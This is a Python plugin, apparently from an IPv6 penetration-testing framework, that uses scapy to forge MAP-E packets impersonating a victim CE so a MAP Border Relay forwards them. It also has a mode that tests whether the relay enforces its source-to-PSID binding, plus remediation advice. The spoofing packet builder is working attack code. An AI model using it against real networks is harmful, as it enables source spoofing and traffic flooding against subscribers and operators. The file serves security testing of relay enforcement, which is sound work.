"""MAP valid-rule source injection (survey 6.1).

Root cause: a MAP BR's anti-spoofing check only verifies that the IPv4 address and source
port embedded in a packet's IPv6 source belong to *some* valid MAP rule - not that the
packet actually came from the CE that owns them (RFC 7597 Sec 8.1, Sec 10; the RFC scopes
its "no new spoofing" claim to spoofing that would not already exist in IPv6). Al-Azzawi &
Lencse (Computer Journal 2024, MAP-T/Jool) measured this: forged SYNs with a *random*
source port were dropped, but forged SYNs reusing a *valid in-rule* source port were
forwarded by the BR; at 10,000 pps a legitimate client saw 11% loss.

This forges a MAP-E packet from a victim CE's IPv6 source using a source port drawn from
that CE's PSID port set (RFC 7597 App. B), so it passes the BR rule check. ``--out-of-rule``
instead picks a port from a different PSID, which a conformant BR must drop and count -
letting you test whether the BR actually enforces the check.

The forged outer source is built with :func:`wire.map_ce_address`, so its interface
identifier actually *encodes* the victim CE's IPv4 + PSID (RFC 7597 Sec 5.2). That is what
makes the test meaningful: a real BR binding check (Sec 8.1) reads the PSID out of the
source and compares it to the PSID the inner source port falls in - in-rule they agree
(forward), ``--out-of-rule`` they disagree (drop). A forgery whose source did not encode
the PSID would be dropped for the wrong reason (or pass a check that never ran).
"""
from __future__ import annotations

from scapy.layers.inet import IP, TCP, UDP
from scapy.layers.inet6 import IPv6
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class PortInject(AttackPlugin):
    id = "mape-port-inject"
    name = "MAP valid-rule source injection"
    category = "mape"
    aliases = ("mape-inject", "map-port-inject")
    description = (
        "Forge a MAP-E packet from a victim CE's IPv6 source using an in-rule source port "
        "(RFC 7597 port set) so the BR forwards it; --out-of-rule tests BR enforcement."
    )
    survey_ref = "6.1"
    rfc_refs = ("RFC 7597 Sec 8.1", "RFC 7597 Sec 10", "RFC 7597 App. B")
    efficacy = (
        "Forwarded only when the forged source port falls inside the victim CE's MAP rule port "
        "set (RFC 7597); a BR that enforces the source-to-PSID binding drops out-of-rule "
        "packets (what --out-of-rule tests)."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("br", "MAP Border Relay IPv6 address (outer destination)",
                         default="2001:db8:a::1"),
            PluginOption("ce", "explicit victim CE MAP IPv6 source to forge (outer source); "
                         "default is computed from --ce-prefix + --inner-src + --psid so its "
                         "IID encodes the PSID (RFC 7597 Sec 5.2)", default=None),
            PluginOption("ce-prefix", "the victim CE's MAP rule IPv6 prefix (used to build the "
                         "default EA-encoded source)", default="2001:db8:ce00::/40"),
            PluginOption("inner-src", "the CE's shared public IPv4 address", default="198.51.100.5"),
            PluginOption("inner-dst", "inner IPv4 destination (the server)", default="203.0.113.1"),
            PluginOption("psid", "the CE's Port-Set ID (must match the --ce source's EA-bits)",
                         default=5, type=int),
            PluginOption("psid-len", "PSID bit length (sharing ratio)", default=8, type=int),
            PluginOption("psid-offset", "PSID offset 'a' (RFC 7597 default 6)", default=6, type=int),
            PluginOption("out-of-rule", "use a port from a DIFFERENT PSID (BR must drop it)",
                         is_flag=True, default=False),
            PluginOption("dport", "inner destination port", default=80, type=int),
            PluginOption("proto", "inner transport", default="tcp-syn", choices=["tcp-syn", "udp"]),
            PluginOption("br-mac", "explicit BR/next-hop MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        br = ctx.opt("br", "2001:db8:a::1")
        isrc = ctx.opt("inner-src", "198.51.100.5")
        idst = ctx.opt("inner-dst", "203.0.113.1")
        dport = int(ctx.opt("dport", 80))
        psid = int(ctx.opt("psid", 5))
        plen = int(ctx.opt("psid-len", 8))
        off = int(ctx.opt("psid-offset", 6))
        # The forged source ALWAYS encodes the victim CE's own PSID (RFC 7597 Sec 5.2); only
        # the inner source port changes between in-rule and out-of-rule, so the BR's binding
        # check (source-PSID vs port-PSID) is what accepts or drops - the real test.
        ce = ctx.opt("ce") or wire.map_ce_address(
            ctx.opt("ce-prefix", "2001:db8:ce00::/40"), isrc, psid)

        used_psid = psid
        if ctx.opt("out-of-rule") and plen > 0:
            used_psid = (psid + 1) & ((1 << plen) - 1)   # a PSID the CE does not own
        sport = wire.map_psid_port(used_psid, plen, off)

        if ctx.opt("proto", "tcp-syn") == "udp":
            inner = IP(src=isrc, dst=idst) / UDP(sport=sport, dport=dport) / Raw(b"\x00" * 8)
        else:
            inner = IP(src=isrc, dst=idst) / TCP(sport=sport, dport=dport, flags="S")

        nmac = wire.peer_mac(br, ctx.interface,
                             sending=ctx.mode.sends_packets, explicit=ctx.opt("br-mac"))
        return [wire.ether_for(br, src_mac, nmac) / IPv6(src=ce, dst=br) / inner]

    def remediation(self) -> str:
        return (
            "Recognise MAP's rule check validates the source is *some* valid CE, not *this* "
            "CE; add source-address validation on the access network (SAVI) against on-link "
            "spoofing, and prefer Address-Dependent Filtering + a CE DNS proxy (RFC 7597 Sec 10)."
        )
